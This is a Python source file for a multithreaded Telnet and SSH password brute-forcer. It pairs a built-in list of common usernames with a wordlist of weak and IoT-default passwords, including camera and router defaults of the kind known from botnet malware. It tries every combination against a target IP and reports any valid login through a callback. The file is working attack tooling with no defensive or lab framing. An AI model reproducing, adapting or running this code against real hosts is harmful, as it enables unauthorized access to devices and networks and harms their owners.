import telnetlib
import paramiko
import socket
import threading
import time

# Built-in mini wordlist (top 200 common passwords)
BUILTIN_WORDLIST = [
    'admin', '12345', '123456', 'password', '123456789', '12345678', '1234567890',
    'qwerty', '1234', '1234567', '123', 'root', 'admin123', 'pass', 'pass123',
    '123123', 'test', 'guest', 'letmein', 'monkey', 'dragon', 'master', '696969',
    '123321', '111111', '000000', '888888', 'abc123', '654321', '666666',
    'changeme', 'default', 'user', 'service', 'operator', 'manager', 'supervisor',
    'secret', 'iloveyou', 'sunshine', 'princess', 'football', 'baseball', 'shadow',
    'michael', 'access', 'hello', 'hack123', 'hack', 'exploit', 'vizxv', 'jvbzd',
    'hi3518', 'hi3516', '7ujMko0admin', 'tlJwpbo6', 'meinsm', '1111111',
    'ubnt', 'raspberry', 'openelec', 'xbmc', 'kodi', 'pi', 'debian', 'ubuntu',
    'toor', 'r00t', 'adm', 'login', 'ftp', 'oracle', 'cisco', 'juniper',
    'netgear', 'linksys', 'dlink', 'tplink', 'zte', 'huawei', 'hikvision',
    'dahua', 'axis', 'samsung', 'sony', 'lg', 'panasonic', 'philips',
    '123qwe', 'qwe123', 'qwerty123', 'zaq12wsx', '1q2w3e4r',
    'P@ssw0rd', 'Passw0rd', 'P@55w0rd', 'Password1', 'Admin123',
    'welcome', 'welcome1', 'summer', 'winter', 'spring', 'autumn',
    'trustno1', 'batman', 'superman', 'naruto', 'pokemon',
    '0', '1', '12', '12345', '123456789', '1111', '2222', '3333',
    '',  # empty password
    '!@#$%', 'qwertyuiop', 'asdfghjkl', 'zxcvbnm',
    'ipcam', 'ipcamera', 'camera', 'dvr', 'nvr', 'surveillance',
    'system', 'sysadmin', 'webadmin', 'webmaster',
    'support', 'tech', 'office', 'home', 'house',
    'temp', 'tmp', 'backup', 'bak', 'old',
    'setup', 'config', 'defaults', 'initial',
    'changeme123', 'changemenow', 'pleasechange',
    'x', 'xx', 'xxx', 'xxxx', 'xxxxx',
    'admin1', 'admin2', 'admin1234', 'admin12345',
    'root123', 'rootadmin', 'rootpass',
    'password123', 'passw0rd', 'p@ssword', 'pa$$word',
    '1234qwer', 'qwer1234', '1qaz2wsx', 'qazwsx',
    'disable', 'disabled', 'enable', 'enabled',
    'start', 'stop', 'pause', 'reset', 'restart',
    'alpha', 'beta', 'gamma', 'delta', 'omega',
    'demo', 'sample', 'example', 'template',
]

class BruteSession:
    def __init__(self, ip, port=23, protocol='telnet', callback=None):
        self.ip = ip
        self.port = port
        self.protocol = protocol
        self.callback = callback
        self.running = False
        self.found = None
        self.attempts = 0
        self.lock = threading.Lock()

    def _emit(self, event_type, data):
        if self.callback:
            try:
                self.callback(event_type, data)
            except:
                pass

    def try_telnet(self, username, password, timeout=5):
        try:
            tn = telnetlib.Telnet(self.ip, self.port, timeout=timeout)
            tn.expect([b'login:', b'Login:', b'Username:', b'user:'], timeout=4)
            tn.write(username.encode() + b'\r\n')
            time.sleep(0.3)
            idx, match, data = tn.expect([b'Password:', b'password:', b'# ', b'$ '], timeout=3)
            if match and match.group(0) in [b'Password:', b'password:']:
                tn.write(password.encode() + b'\r\n')
                time.sleep(0.3)
                idx2, match2, _ = tn.expect([b'# ', b'$ ', b'> ', b'Login incorrect', b'denied'], timeout=4)
                if match2 and match2.group(0) not in [b'Login incorrect', b'denied']:
                    tn.close()
                    return True
                tn.close()
        except:
            pass
        return False

    def try_ssh(self, username, password, timeout=8):
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(
                self.ip, port=self.port,
                username=username, password=password,
                timeout=timeout, allow_agent=False, look_for_keys=False,
                disabled_algorithms={'keys': ['rsa-sha2-256', 'rsa-sha2-512']}
            )
            client.close()
            return True
        except paramiko.AuthenticationException:
            return False
        except:
            return None  # connection error, not auth failure

    def run(self, wordlist=None, threads=10):
        wordlist = wordlist or BUILTIN_WORDLIST
        self.running = True
        self.attempts = 0
        self.found = None

        # Common usernames to try
        usernames = ['admin', 'root', 'user', 'guest', 'default', 'service', 'operator', 'manager', 'support', 'admin1', 'test', 'debian', 'ubuntu', 'pi']

        queue = []
        for u in usernames:
            for p in wordlist:
                queue.append((u, p))
                # Also try empty password first
            queue.append((u, ''))

        self._emit('status', f'Starting brute force on {self.ip}:{self.port} - {len(queue)} combos, {threads} threads')

        results_lock = threading.Lock()
        results = []

        def worker(combo_subset):
            for username, password in combo_subset:
                if not self.running or self.found:
                    return
                with self.lock:
                    self.attempts += 1

                if self.attempts % 50 == 0:
                    self._emit('progress', {'attempts': self.attempts, 'ip': self.ip})

                if self.protocol == 'ssh':
                    result = self.try_ssh(username, password)
                else:
                    result = self.try_telnet(username, password)

                if result:
                    with results_lock:
                        self.found = (username, password)
                        self._emit('found', {
                            'ip': self.ip,
                            'username': username,
                            'password': password,
                            'protocol': self.protocol,
                            'attempts': self.attempts
                        })
                        self.running = False
                        return

        # Split work across threads
        chunk_size = max(1, len(queue) // threads)
        threads_list = []
        for i in range(threads):
            start = i * chunk_size
            end = start + chunk_size if i < threads - 1 else len(queue)
            t = threading.Thread(target=worker, args=(queue[start:end],), daemon=True)
            t.start()
            threads_list.append(t)

        for t in threads_list:
            t.join(timeout=120)

        self.running = False
        if not self.found:
            self._emit('status', f'Brute force complete: {self.attempts} attempts, no valid creds found')
        return results

    def stop(self):
        self.running = False

def brute_force(ip, port=23, protocol='telnet', wordlist=None, callback=None, threads=15):
    session = BruteSession(ip, port, protocol, callback)
    session.run(wordlist=wordlist, threads=threads)
    return session.found, session.attempts
